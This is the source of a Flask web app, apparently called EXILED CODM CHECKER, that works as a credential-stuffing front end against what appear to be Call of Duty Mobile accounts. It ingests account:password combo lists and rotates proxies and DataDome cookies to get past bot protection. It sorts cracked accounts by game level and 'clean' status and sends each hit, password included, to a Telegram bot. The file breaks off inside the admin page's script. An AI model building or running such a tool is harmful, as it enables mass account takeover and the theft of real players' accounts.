"""
EXILED CODM CHECKER — xailed
Compatible with: Render.com free/paid web service
Import your vc.py as `th` (rename vc.py → th.py and place in same folder)
"""

import os, sys, json, time, threading, traceback, zipfile, io
from pathlib import Path
from collections import deque
from datetime import datetime, timezone, timedelta
from functools import wraps

from flask import (
    Flask, render_template_string, request, jsonify,
    redirect, url_for, session, send_file
)
from werkzeug.utils import secure_filename

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import th as checker
except ImportError:
    raise SystemExit("th.py not found — place app.py in the same folder as th.py")

import requests as _requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ── app setup ──────────────────────────────────────────────────────────────────
app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", os.urandom(24).hex())

UPLOAD_FOLDER  = Path("/tmp/uploads")
RESULTS_FOLDER = Path("/tmp/Results")
UPLOAD_FOLDER.mkdir(parents=True, exist_ok=True)
RESULTS_FOLDER.mkdir(parents=True, exist_ok=True)

# ── admin credentials (set via env or defaults) ───────────────────────────────
ADMIN_USER = os.environ.get("ADMIN_USER", "admin")
ADMIN_PASS = os.environ.get("ADMIN_PASS", "exiled2024")

# ── persistent admin config (in-memory, lost on restart — acceptable for free tier) ──
_admin_config = {
    "proxies": [],        # list of proxy strings
    "cookies": [],        # list of cookie strings
    "proxy_file": None,   # path to temp proxy file
    "cookie_file": None,  # path to temp cookie file
}
_admin_lock = threading.Lock()

# ── global checker state ───────────────────────────────────────────────────────
_state_lock = threading.Lock()
_state = {
    "running": False, "stop_flag": False,
    "total": 0, "checked": 0, "valid": 0, "invalid": 0,
    "has_codm": 0, "no_codm": 0, "clean": 0, "not_clean": 0,
    "errors": 0, "start_time": None, "threads": 10,
    "combo_file": None,
    "last_results_dir": None,
    "tg_token": "", "tg_chat_id": "",
}
_logs: deque = deque(maxlen=500)
_log_lock = threading.Lock()
_checker_thread = None

def _push_log(msg: str, tag: str = "info"):
    ts = (datetime.utcnow() + timedelta(hours=8)).strftime("%H:%M:%S")
    with _log_lock:
        _logs.appendleft({"ts": ts, "msg": msg, "tag": tag})

def _reset_stats():
    with _state_lock:
        _state.update({
            "running": False, "stop_flag": False,
            "total": 0, "checked": 0, "valid": 0, "invalid": 0,
            "has_codm": 0, "no_codm": 0, "clean": 0, "not_clean": 0,
            "errors": 0, "start_time": None,
            "last_results_dir": None,
        })
    with _log_lock:
        _logs.clear()

# ── auth helpers ───────────────────────────────────────────────────────────────
def admin_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get("admin_logged_in"):
            return redirect(url_for("admin_login"))
        return f(*args, **kwargs)
    return decorated

# ── telegram helper ────────────────────────────────────────────────────────────
def _tg_send(token, chat_id, text):
    if not token or not chat_id:
        return
    try:
        _requests.post(
            f"https://api.telegram.org/bot{token}/sendMessage",
            json={"chat_id": chat_id, "text": text, "parse_mode": "HTML"},
            timeout=8
        )
    except Exception:
        pass

# ── checker thread ─────────────────────────────────────────────────────────────
def _run_checker(combo_path, proxy_path, cookie_path, num_threads, tg_token, tg_chat_id):
    from concurrent.futures import ThreadPoolExecutor, as_completed

    accounts = []
    try:
        with open(combo_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                acc, pw = checker.clean_account_line(line)
                if acc and pw:
                    accounts.append((acc, pw))
    except Exception as e:
        _push_log(f"Failed to read combo: {e}", "error")
        with _state_lock:
            _state["running"] = False
        return

    if not accounts:
        _push_log("No valid accounts in combo file.", "error")
        with _state_lock:
            _state["running"] = False
        return

    with _state_lock:
        _state["total"] = len(accounts)
        _state["start_time"] = time.time()

    _push_log(f"Loaded {len(accounts):,} accounts", "info")

    proxy_mgr = None
    if proxy_path and os.path.exists(proxy_path):
        proxy_mgr = checker.ProxyManager(proxy_path)
        if proxy_mgr.is_loaded():
            _push_log(f"Loaded {len(proxy_mgr.proxies)} proxies", "info")
        else:
            proxy_mgr = None
            _push_log("No valid proxies — running direct", "warn")
    else:
        _push_log("No proxy file — running direct", "warn")

    if cookie_path and os.path.exists(cookie_path):
        _orig = checker.CookieManager.load_initial_cookies
        def _patched(self_):
            try:
                with open(cookie_path, 'r') as f:
                    for line in f:
                        c = line.strip()
                        if c and c not in self_.banned_cookies:
                            self_.live_cookies.append(c)
            except Exception:
                pass
        checker.CookieManager.load_initial_cookies = _patched
        cookie_mgr = checker.CookieManager()
        checker.CookieManager.load_initial_cookies = _orig
        _push_log(f"Loaded {len(cookie_mgr.live_cookies)} cookies", "info")
    else:
        cookie_mgr = checker.CookieManager()

    results_dir = RESULTS_FOLDER / f"run_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
    results_dir.mkdir(parents=True, exist_ok=True)
    with _state_lock:
        _state["last_results_dir"] = str(results_dir)

    class _WebResultsManager:
        def __init__(self):
            self.base_dir = results_dir
            self._lock = threading.Lock()
            self._counter = 0
            self._file_locks = {}
            self._locks_meta = threading.Lock()
        def _get_flock(self, fp):
            fp = str(fp)
            with self._locks_meta:
                if fp not in self._file_locks:
                    self._file_locks[fp] = threading.Lock()
                return self._file_locks[fp]
        def _next_index(self):
            with self._lock:
                self._counter += 1
                return self._counter
        def _db_enqueue(self, combo): pass
        def db_flush_final(self): pass
        def _db_flush_batch(self, force=False): pass
        def _append_line(self, filepath, line):
            filepath = Path(filepath)
            filepath.parent.mkdir(parents=True, exist_ok=True)
            with self._get_flock(filepath):
                with open(filepath, "a", encoding="utf-8") as f:
                    f.write(line.strip() + "\n")
        def _write_sorted(self, filepath, entry):
            filepath = Path(filepath)
            filepath.parent.mkdir(parents=True, exist_ok=True)
            with self._get_flock(filepath):
                with open(filepath, "a", encoding="utf-8") as f:
                    f.write(entry.strip() + "\n" + "=" * 60 + "\n")
        def add_account(self, account_data):
            if account_data.get("is_error"):
                return
            combo = f"{account_data.get('account','')}:{account_data.get('password','')}"
            has_codm = account_data.get("has_codm", False)
            is_clean = account_data.get("is_clean", False)
            self._append_line(self.base_dir / "Valid Accounts.txt", combo)
            if has_codm:
                self._append_line(self.base_dir / "CODM Hits.txt", combo)
                lvl = int(account_data.get("codm_level", 0) or 0)
                if lvl <= 100:   bucket = "1-100.txt"
                elif lvl <= 200: bucket = "101-200.txt"
                elif lvl <= 350: bucket = "201-350.txt"
                else:            bucket = "351-400.txt"
                (self.base_dir / "Level").mkdir(exist_ok=True)
                self._append_line(self.base_dir / "Level" / bucket, combo)
            clean_file = "Clean Accounts.txt" if is_clean else "Not Clean Accounts.txt"
            self._append_line(self.base_dir / clean_file, combo)

    results_mgr = _WebResultsManager()

    class _FakeLiveStats:
        def __init__(self):
            self.total_accounts = len(accounts)
            self.current_account = ""
        def update_stats(self, **kw): pass
        def update_highest(self, *a): pass
        def add_codm_details(self, *a): pass
        def push_result(self, **kw): pass
        def get_stats(self): return {}

    live_stats = _FakeLiveStats()

    class _FakeFileManager:
        def remove_line_from_file(self, *a): pass
        @property
        def _file_lock(self): return threading.Lock()

    file_mgr = _FakeFileManager()

    _tl = threading.local()
    def _get_session():
        if not hasattr(_tl, "sess"):
            s = _requests.Session()
            dm = checker.DataDomeManager()
            if proxy_mgr and proxy_mgr.is_loaded():
                s.proxies.update(proxy_mgr.get_next())
            proxy_dict = dict(s.proxies) if proxy_mgr and proxy_mgr.is_loaded() else None
            cks = cookie_mgr.get_valid_cookies()
            if cks:
                checker.applyck(s, "; ".join(cks))
                for part in cks[-1].split(";"):
                    if part.strip().startswith("datadome="):
                        dm.set_datadome(part.split("=", 1)[1].strip())
                        break
            else:
                dd = checker.get_datadome_cookie(s, proxies=proxy_dict, proxy_manager=proxy_mgr)
                if dd:
                    dm.set_datadome(dd)
                    dm.set_session_datadome(s, dd)
            checker.init_ga_cookies(s)
            _tl.sess, _tl.dm = s, dm
        return _tl.sess, _tl.dm

    def _worker(acc_pw):
        account, password = acc_pw
        with _state_lock:
            if _state["stop_flag"]:
                return
        try:
            session_obj, dm = _get_session()
            status, account_data = checker.processaccount(
                session_obj, account, password,
                cookie_mgr, dm, live_stats,
                results_mgr, file_mgr,
                str(combo_path), False,
                suppress_print=True,
                proxy_manager=proxy_mgr
            )
        except Exception as e:
            status, account_data = "ERROR", {"is_error": True, "error_reason": str(e)[:60]}

        with _state_lock:
            _state["checked"] += 1
            if status == "DONE" and account_data and not account_data.get("is_error"):
                _state["valid"] += 1
                if account_data.get("has_codm"):
                    _state["has_codm"] += 1
                    tag = "codm"
                    lvl    = account_data.get("codm_level", 0)
                    nick   = account_data.get("codm_nickname", "N/A")
                    region = account_data.get("codm_region", "N/A")
                    clean_s = "CLEAN" if account_data.get("is_clean") else "NOT CLEAN"
                    if account_data.get("is_clean"):
                        _state["clean"] += 1
                    else:
                        _state["not_clean"] += 1
                    msg = f"[+] CODM HIT | {account} | Lv.{lvl} {nick} [{region}] | {clean_s}"
                    tg_msg = (
                        f"<b>[!] CODM HIT</b>\n"
                        f"Account: <code>{account}:{password}</code>\n"
                        f"Level: {lvl} | Nick: {nick} | Region: {region}\n"
                        f"Status: {clean_s}"
                    )
                    threading.Thread(target=_tg_send, args=(tg_token, tg_chat_id, tg_msg), daemon=True).start()
                else:
                    _state["no_codm"] += 1
                    tag = "valid"
                    if account_data.get("is_clean"):
                        _state["clean"] += 1
                    else:
                        _state["not_clean"] += 1
                    msg = f"[+] VALID (no CODM) | {account}"
            elif status in ("ERROR", "DONE") and account_data and account_data.get("is_error"):
                reason = account_data.get("error_reason", "Unknown")
                if any(k in reason.lower() for k in ("password", "exist", "credential")):
                    _state["invalid"] += 1
                    tag = "invalid"
                    msg = f"[-] INVALID | {account} | {reason}"
                else:
                    _state["errors"] += 1
                    tag = "error"
                    msg = f"[!] ERROR | {account} | {reason}"
            else:
                _state["errors"] += 1
                tag = "error"
                msg = f"[!] ERROR | {account}"

        _push_log(msg, tag)

    _push_log(f"Starting with {num_threads} thread(s)...", "info")

    try:
        with ThreadPoolExecutor(max_workers=num_threads) as ex:
            futures = []
            for ap in accounts:
                with _state_lock:
                    if _state["stop_flag"]:
                        break
                futures.append(ex.submit(_worker, ap))

            for fut in as_completed(futures):
                with _state_lock:
                    if _state["stop_flag"]:
                        for f in futures:
                            f.cancel()
                        break
                try:
                    fut.result()
                except Exception:
                    pass
    except Exception as e:
        _push_log(f"Executor error: {e}", "error")
    finally:
        with _state_lock:
            _state["running"] = False
            _state["stop_flag"] = False
        _push_log(f"Done. Results saved to server.", "info")

# ── routes — checker ───────────────────────────────────────────────────────────
@app.route("/")
def index():
    return render_template_string(HTML_CHECKER)

@app.route("/upload", methods=["POST"])
def upload():
    saved = {}
    for field in ("combo",):
        f = request.files.get(field)
        if f and f.filename:
            fname = secure_filename(f.filename)
            dest = UPLOAD_FOLDER / fname
            f.save(dest)
            saved[field] = str(dest)
    return jsonify({"ok": True, "files": saved})

@app.route("/start", methods=["POST"])
def start():
    global _checker_thread
    with _state_lock:
        if _state["running"]:
            return jsonify({"ok": False, "msg": "Already running"})

    data = request.json or {}
    num_threads = max(1, min(100, int(data.get("threads", 10))))
    combo_path  = data.get("combo_file")
    tg_token    = data.get("tg_token", "").strip()
    tg_chat_id  = data.get("tg_chat_id", "").strip()

    if not combo_path or not os.path.exists(combo_path):
        return jsonify({"ok": False, "msg": "No valid combo file"})

    # Use admin-configured proxies and cookies
    with _admin_lock:
        proxy_path  = _admin_config.get("proxy_file")
        cookie_path = _admin_config.get("cookie_file")

    _reset_stats()
    with _state_lock:
        _state["running"]    = True
        _state["threads"]    = num_threads
        _state["combo_file"] = combo_path
        _state["tg_token"]   = tg_token
        _state["tg_chat_id"] = tg_chat_id

    _checker_thread = threading.Thread(
        target=_run_checker,
        args=(combo_path, proxy_path, cookie_path, num_threads, tg_token, tg_chat_id),
        daemon=True
    )
    _checker_thread.start()
    return jsonify({"ok": True})

@app.route("/stop", methods=["POST"])
def stop():
    with _state_lock:
        if not _state["running"]:
            return jsonify({"ok": False, "msg": "Not running"})
        _state["stop_flag"] = True
    _push_log("[-] Stop signal sent — draining threads...", "warn")
    return jsonify({"ok": True})

@app.route("/reset", methods=["POST"])
def reset():
    with _state_lock:
        if _state["running"]:
            return jsonify({"ok": False, "msg": "Stop first"})
    _reset_stats()
    return jsonify({"ok": True})

@app.route("/status")
def status():
    with _state_lock:
        s = dict(_state)
    with _log_lock:
        logs = list(_logs)

    elapsed = speed = eta = 0
    if s["start_time"]:
        elapsed = int(time.time() - s["start_time"])
        if elapsed > 0 and s["checked"] > 0:
            speed = s["checked"] / elapsed
            remaining = s["total"] - s["checked"]
            eta = int(remaining / speed) if speed > 0 else 0

    ph_now = datetime.utcnow() + timedelta(hours=8)
    pct    = round(s["checked"] / s["total"] * 100, 1) if s["total"] else 0

    has_results = bool(s.get("last_results_dir") and
                       Path(s["last_results_dir"]).exists() and
                       not s["running"])

    return jsonify({
        **s,
        "elapsed": elapsed, "speed": round(speed, 2),
        "eta": eta,
        "ph_time": ph_now.strftime("%I:%M:%S %p"),
        "ph_date": ph_now.strftime("%b %d, %Y"),
        "pct": pct,
        "logs": logs[:120],
        "has_results": has_results,
    })

@app.route("/download_results")
def download_results():
    with _state_lock:
        results_dir = _state.get("last_results_dir")

    if not results_dir or not Path(results_dir).exists():
        return "No results available", 404

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        rpath = Path(results_dir)
        for fpath in rpath.rglob("*"):
            if fpath.is_file():
                zf.write(fpath, fpath.relative_to(rpath.parent))
    buf.seek(0)
    fname = f"results_{Path(results_dir).name}.zip"
    return send_file(buf, as_attachment=True, download_name=fname, mimetype="application/zip")

# ── routes — admin ─────────────────────────────────────────────────────────────
@app.route("/admin/login", methods=["GET", "POST"])
def admin_login():
    error = ""
    if request.method == "POST":
        u = request.form.get("username", "")
        p = request.form.get("password", "")
        if u == ADMIN_USER and p == ADMIN_PASS:
            session["admin_logged_in"] = True
            return redirect(url_for("admin_dashboard"))
        error = "Invalid credentials"
    return render_template_string(HTML_LOGIN, error=error)

@app.route("/admin/logout")
def admin_logout():
    session.pop("admin_logged_in", None)
    return redirect(url_for("index"))

@app.route("/admin")
@admin_required
def admin_dashboard():
    with _admin_lock:
        cfg = dict(_admin_config)
    return render_template_string(HTML_ADMIN, cfg=cfg)

@app.route("/admin/save_proxies", methods=["POST"])
@admin_required
def admin_save_proxies():
    data = request.json or {}
    raw = data.get("proxies", "").strip()
    lines = [l.strip() for l in raw.splitlines() if l.strip()]
    proxy_path = UPLOAD_FOLDER / "_admin_proxies.txt"
    proxy_path.write_text("\n".join(lines), encoding="utf-8")
    with _admin_lock:
        _admin_config["proxies"] = lines
        _admin_config["proxy_file"] = str(proxy_path) if lines else None
    return jsonify({"ok": True, "count": len(lines)})

@app.route("/admin/save_cookies", methods=["POST"])
@admin_required
def admin_save_cookies():
    data = request.json or {}
    raw = data.get("cookies", "").strip()
    lines = [l.strip() for l in raw.splitlines() if l.strip()]
    cookie_path = UPLOAD_FOLDER / "_admin_cookies.txt"
    cookie_path.write_text("\n".join(lines), encoding="utf-8")
    with _admin_lock:
        _admin_config["cookies"] = lines
        _admin_config["cookie_file"] = str(cookie_path) if lines else None
    return jsonify({"ok": True, "count": len(lines)})

@app.route("/admin/upload_proxies", methods=["POST"])
@admin_required
def admin_upload_proxies():
    f = request.files.get("file")
    if not f:
        return jsonify({"ok": False, "msg": "No file"})
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    proxy_path = UPLOAD_FOLDER / "_admin_proxies.txt"
    proxy_path.write_text("\n".join(lines), encoding="utf-8")
    with _admin_lock:
        _admin_config["proxies"] = lines
        _admin_config["proxy_file"] = str(proxy_path) if lines else None
    return jsonify({"ok": True, "count": len(lines)})

@app.route("/admin/upload_cookies", methods=["POST"])
@admin_required
def admin_upload_cookies():
    f = request.files.get("file")
    if not f:
        return jsonify({"ok": False, "msg": "No file"})
    content = f.read().decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    cookie_path = UPLOAD_FOLDER / "_admin_cookies.txt"
    cookie_path.write_text("\n".join(lines), encoding="utf-8")
    with _admin_lock:
        _admin_config["cookies"] = lines
        _admin_config["cookie_file"] = str(cookie_path) if lines else None
    return jsonify({"ok": True, "count": len(lines)})

@app.route("/admin/status")
@admin_required
def admin_status():
    with _admin_lock:
        return jsonify({
            "proxy_count": len(_admin_config["proxies"]),
            "cookie_count": len(_admin_config["cookies"]),
            "proxy_file": bool(_admin_config["proxy_file"]),
            "cookie_file": bool(_admin_config["cookie_file"]),
        })

# ══════════════════════════════════════════════════════════════════════════════
# HTML — LOGIN
# ══════════════════════════════════════════════════════════════════════════════
HTML_LOGIN = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"/>
<meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>Admin Login — EXILED CODM</title>
<link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&family=Rajdhani:wght@600;700&family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet"/>
<style>
:root{
  --bg:#0d0a14;--card:#131020;--border:#2a1f3d;--border2:#3d2d5a;
  --gold:#e8a020;--pink:#c44f8a;--purple:#7c3aed;--blue:#2d7ff9;
  --green:#22c55e;--red:#ef4444;--muted:#5a4a7a;--text:#d8c8f0;
}
*{box-sizing:border-box;margin:0;padding:0}
body{min-height:100vh;background:var(--bg);display:flex;align-items:center;
  justify-content:center;font-family:'Rajdhani',sans-serif;font-weight:700}
.box{background:var(--card);border:1px solid var(--border2);border-radius:10px;
  padding:40px 36px;width:360px;max-width:95vw}
.logo{font-family:'Share Tech Mono',monospace;font-size:1.3rem;letter-spacing:3px;
  color:#fff;text-shadow:0 0 20px rgba(45,127,249,.8);margin-bottom:4px}
.logo span{color:var(--gold)}
.sub{font-size:.55rem;letter-spacing:4px;color:var(--muted);font-family:'JetBrains Mono',monospace;margin-bottom:28px}
label{font-size:.55rem;letter-spacing:2px;color:var(--muted);display:block;margin-bottom:6px;
  font-family:'JetBrains Mono',monospace;text-transform:uppercase}
input{width:100%;background:rgba(7,4,16,.8);border:1px solid var(--border2);border-radius:5px;
  padding:10px 14px;color:var(--text);font-family:'JetBrains Mono',monospace;font-size:.82rem;
  outline:none;margin-bottom:16px;transition:border-color .2s}
input:focus{border-color:var(--pink)}
.btn{width:100%;padding:12px;background:rgba(196,79,138,.15);color:var(--pink);
  border:1px solid rgba(196,79,138,.5);border-radius:5px;cursor:pointer;
  font-family:'JetBrains Mono',monospace;font-weight:700;font-size:.78rem;letter-spacing:2px;
  text-transform:uppercase;transition:background .2s}
.btn:hover{background:rgba(196,79,138,.28)}
.err{color:var(--red);font-size:.65rem;font-family:'JetBrains Mono',monospace;
  margin-bottom:14px;padding:8px 12px;background:rgba(239,68,68,.08);
  border:1px solid rgba(239,68,68,.3);border-radius:4px}
</style>
</head>
<body>
<div class="box">
  <div class="logo">EXI<span>LED</span> CODM</div>
  <div class="sub">Admin Access</div>
  {% if error %}<div class="err">[!] {{ error }}</div>{% endif %}
  <form method="POST">
    <label>Username</label>
    <input type="text" name="username" autocomplete="off" required/>
    <label>Password</label>
    <input type="password" name="password" required/>
    <button class="btn" type="submit">[ > ] Login</button>
  </form>
</div>
</body>
</html>"""

# ══════════════════════════════════════════════════════════════════════════════
# HTML — ADMIN DASHBOARD
# ══════════════════════════════════════════════════════════════════════════════
HTML_ADMIN = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"/>
<meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>Admin Dashboard — EXILED CODM</title>
<link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&family=Rajdhani:wght@600;700&family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet"/>
<style>
:root{
  --bg:#0d0a14;--bg2:#100d1a;--card:#131020;--card2:#171225;
  --border:#2a1f3d;--border2:#3d2d5a;
  --gold:#e8a020;--pink:#c44f8a;--purple:#7c3aed;--blue:#2d7ff9;
  --green:#22c55e;--red:#ef4444;--yellow:#eab308;--cyan:#06b6d4;
  --muted:#5a4a7a;--text:#d8c8f0;--text2:#9a88c0;
  --glow-pink:0 0 14px rgba(196,79,138,.35);
  --glow-gold:0 0 14px rgba(232,160,32,.35);
}
*{box-sizing:border-box;margin:0;padding:0}
html,body{min-height:100%;background:var(--bg);color:var(--text);
  font-family:'Rajdhani',sans-serif;font-weight:700}
body::before{content:'';position:fixed;inset:0;
  background:repeating-linear-gradient(0deg,transparent,transparent 2px,rgba(20,0,50,.05) 2px,rgba(20,0,50,.05) 4px);
  pointer-events:none;z-index:9999}

/* NAV */
.nav{
  position:sticky;top:0;z-index:100;
  background:rgba(13,10,20,.95);border-bottom:1px solid var(--border2);
  padding:0 20px;height:56px;
  display:flex;align-items:center;justify-content:space-between;
  backdrop-filter:blur(12px)
}
.nav-logo{font-family:'Share Tech Mono',monospace;font-size:1.1rem;letter-spacing:3px;
  color:#fff;text-shadow:0 0 16px rgba(45,127,249,.7)}
.nav-logo span{color:var(--gold)}
.nav-links{display:flex;gap:6px}
.nav-link{
  padding:7px 16px;border-radius:4px;border:1px solid var(--border2);
  font-family:'JetBrains Mono',monospace;font-size:.65rem;letter-spacing:1px;
  text-transform:uppercase;cursor:pointer;text-decoration:none;
  color:var(--muted);transition:all .2s
}
.nav-link:hover{border-color:var(--pink);color:var(--pink)}
.nav-link.active{background:rgba(196,79,138,.12);color:var(--pink);border-color:rgba(196,79,138,.5)}
.nav-link.logout{color:var(--red);border-color:rgba(239,68,68,.3)}
.nav-link.logout:hover{background:rgba(239,68,68,.1)}

.wrap{max-width:1000px;margin:0 auto;padding:24px 16px}

/* PAGE TITLE */
.page-title{
  font-family:'Share Tech Mono',monospace;font-size:1rem;letter-spacing:4px;
  color:var(--muted);margin-bottom:24px;
  display:flex;align-items:center;gap:10px
}
.page-title::before{content:'//';color:var(--pink);font-size:1.1rem}

/* STATUS STRIP */
.status-strip{
  display:grid;grid-template-columns:1fr 1fr;gap:12px;margin-bottom:24px
}
.strip-card{
  background:var(--card);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;display:flex;align-items:center;gap:14px
}
.strip-icon{
  width:44px;height:44px;border-radius:8px;display:flex;align-items:center;justify-content:center;
  flex-shrink:0
}
.strip-icon.proxy{background:rgba(232,160,32,.12);border:1px solid rgba(232,160,32,.3)}
.strip-icon.cookie{background:rgba(196,79,138,.12);border:1px solid rgba(196,79,138,.3)}
.strip-label{font-size:.5rem;letter-spacing:3px;text-transform:uppercase;
  color:var(--muted);font-family:'JetBrains Mono',monospace}
.strip-val{font-size:1.6rem;font-family:'Share Tech Mono',monospace;line-height:1}
.strip-val.gold{color:var(--gold);text-shadow:var(--glow-gold)}
.strip-val.pink{color:var(--pink);text-shadow:var(--glow-pink)}

/* SECTION PANELS */
.panel{
  background:var(--card);border:1px solid var(--border);border-radius:8px;
  padding:22px;margin-bottom:16px;position:relative
}
.panel-title{
  font-size:.6rem;letter-spacing:3px;text-transform:uppercase;
  color:var(--muted);margin-bottom:16px;font-family:'JetBrains Mono',monospace;
  display:flex;align-items:center;gap:8px
}
.panel-title::before{content:'//';color:var(--pink);opacity:.7}

textarea{
  width:100%;background:rgba(7,4,16,.8);border:1px solid var(--border2);border-radius:6px;
  padding:12px 14px;color:var(--text);font-family:'JetBrains Mono',monospace;font-size:.72rem;
  outline:none;resize:vertical;min-height:140px;line-height:1.6;
  transition:border-color .2s
}
textarea:focus{border-color:var(--pink);box-shadow:0 0 8px rgba(196,79,138,.15)}

.textarea-hint{font-size:.55rem;color:var(--muted);font-family:'JetBrains Mono',monospace;
  margin-top:6px;margin-bottom:14px}

.btn-row{display:flex;gap:10px;flex-wrap:wrap;margin-top:4px}
.btn{
  padding:10px 22px;border-radius:4px;border:1px solid;cursor:pointer;
  font-family:'JetBrains Mono',monospace;font-weight:700;font-size:.7rem;
  letter-spacing:1px;text-transform:uppercase;transition:all .15s
}
.btn:active{transform:scale(.97)}
.btn-pink{background:rgba(196,79,138,.12);color:var(--pink);border-color:rgba(196,79,138,.4)}
.btn-pink:hover{background:rgba(196,79,138,.25);box-shadow:var(--glow-pink)}
.btn-gold{background:rgba(232,160,32,.1);color:var(--gold);border-color:rgba(232,160,32,.35)}
.btn-gold:hover{background:rgba(232,160,32,.2);box-shadow:var(--glow-gold)}
.btn-red{background:rgba(239,68,68,.1);color:var(--red);border-color:rgba(239,68,68,.35)}
.btn-red:hover{background:rgba(239,68,68,.2)}
.btn-muted{background:rgba(90,74,122,.1);color:var(--muted);border-color:var(--border2)}

/* file drop zone */
.drop-zone{
  border:1.5px dashed var(--border2);border-radius:6px;padding:18px;
  text-align:center;cursor:pointer;transition:all .2s;margin-top:12px
}
.drop-zone:hover{border-color:var(--pink);background:rgba(196,79,138,.04)}
.drop-zone input{display:none}
.drop-label{font-family:'JetBrains Mono',monospace;font-size:.62rem;color:var(--muted);
  letter-spacing:1px}
.drop-name{font-size:.6rem;color:var(--green);margin-top:4px;font-family:'JetBrains Mono',monospace}

/* SVG icons */
svg{display:block}

/* toast */
#toast{
  position:fixed;bottom:20px;right:20px;background:var(--card2);
  border:1px solid var(--border2);border-radius:5px;padding:10px 18px;
  font-size:.7rem;font-family:'JetBrains Mono',monospace;
  opacity:0;pointer-events:none;transition:opacity .3s;z-index:9998
}
#toast.show{opacity:1}
@media(max-width:600px){.status-strip{grid-template-columns:1fr}}
</style>
</head>
<body>

<nav class="nav">
  <div class="nav-logo">EXI<span>LED</span> CODM</div>
  <div class="nav-links">
    <a href="/" class="nav-link">[ ~ ] Checker</a>
    <a href="/admin" class="nav-link active">[ # ] Admin</a>
    <a href="/admin/logout" class="nav-link logout">[ x ] Logout</a>
  </div>
</nav>

<div class="wrap">
  <div class="page-title">Admin Dashboard</div>

  <!-- STATUS STRIP -->
  <div class="status-strip">
    <div class="strip-card">
      <div class="strip-icon proxy">
        <svg width="22" height="22" viewBox="0 0 24 24" fill="none">
          <rect x="2" y="3" width="8" height="6" rx="2" stroke="#e8a020" stroke-width="1.8"/>
          <rect x="14" y="3" width="8" height="6" rx="2" stroke="#e8a020" stroke-width="1.8"/>
          <rect x="8" y="15" width="8" height="6" rx="2" stroke="#e8a020" stroke-width="1.8"/>
          <path d="M6 9v3M18 9v3M10 15V12M14 12h-4" stroke="#e8a020" stroke-width="1.5"/>
        </svg>
      </div>
      <div>
        <div class="strip-label">Proxies Loaded</div>
        <div class="strip-val gold" id="sProxies">{{ cfg.proxies|length }}</div>
      </div>
    </div>
    <div class="strip-card">
      <div class="strip-icon cookie">
        <svg width="22" height="22" viewBox="0 0 24 24" fill="none">
          <circle cx="12" cy="12" r="9" stroke="#c44f8a" stroke-width="1.8"/>
          <circle cx="9" cy="10" r="1.2" fill="#c44f8a"/>
          <circle cx="14" cy="8" r="1.2" fill="#c44f8a"/>
          <circle cx="11" cy="15" r="1.2" fill="#c44f8a"/>
          <path d="M15 13a2 2 0 01-2 2" stroke="#c44f8a" stroke-width="1.5" stroke-linecap="round"/>
        </svg>
      </div>
      <div>
        <div class="strip-label">Cookies Loaded</div>
        <div class="strip-val pink" id="sCookies">{{ cfg.cookies|length }}</div>
      </div>
    </div>
  </div>

  <!-- PROXIES PANEL -->
  <div class="panel">
    <div class="panel-title">Proxy Manager</div>
    <textarea id="proxyText" placeholder="Paste proxies here, one per line&#10;Formats: ip:port | ip:port:user:pass | http://ip:port">{{ cfg.proxies | join('\n') }}</textarea>
    <div class="textarea-hint">One proxy per line. Supports: ip:port, ip:port:user:pass, http://...</div>
    <div class="drop-zone" onclick="document.getElementById('proxyFile').click()">
      <input type="file" id="proxyFile" accept=".txt" onchange="uploadFile('proxy',this)"/>
      <div class="drop-label">[ .TXT ] Drop proxy file here or click to browse</div>
      <div class="drop-name" id="proxyFileName"></div>
    </div>
    <div class="btn-row" style="margin-top:14px">
      <button class="btn btn-gold" onclick="saveProxies()">[ > ] Save Proxies</button>
      <button class="btn btn-red" onclick="clearProxies()">[ x ] Clear</button>
    </div>
  </div>

  <!-- COOKIES PANEL -->
  <div class="panel">
    <div class="panel-title">Cookie Manager</div>
    <textarea id="cookieText" placeholder="Paste fresh cookies here, one per line&#10;Full cookie string or just the datadome= value">{{ cfg.cookies | join('\n') }}</textarea>
    <div class="textarea-hint">One cookie string per line. These will be used automatically by the checker.</div>
    <div class="drop-zone" onclick="document.getElementById('cookieFile').click()">
      <input type="file" id="cookieFile" accept=".txt" onchange="uploadFile('cookie',this)"/>
      <div class="drop-label">[ .TXT ] Drop cookie file here or click to browse</div>
      <div class="drop-name" id="cookieFileName"></div>
    </div>
    <div class="btn-row" style="margin-top:14px">
      <button class="btn btn-pink" onclick="saveCookies()">[ > ] Save Cookies</button>
      <button class="btn btn-red" onclick="clearCookies()">[ x ] Clear</button>
    </div>
  </div>

</div>

<div id="toast"></div>
<script>
function toast(msg, color='var(--pink)'){
  const t=document.getElementById('toast');
  t.textContent=msg; t.style.borderColor=color; t.style.color=color;
  t.classList.add('show'); setTimeout(()=>t.classList.remove('show'),2800);
}

async function saveProxies(){
  const txt=document.getElementById('proxyText').value;
  const r=await fetch('/admin/save_proxies',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({proxies:txt})});
  const d=await r.json();
  if(d.ok){
    document.getElementById('sProxies').textContent=d.count;
    toast('[+] Saved '+d.count+' proxies','var(--gold)');
  }else toast('[!] Save failed','var(--red)');
}

async function clearProxies(){
  document.getElementById('proxyText').value='';
  const r=await fetch('/admin/save_proxies',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({proxies:''})});
  const d=await r.json();
  document.getElementById('sProxies').textContent='0';
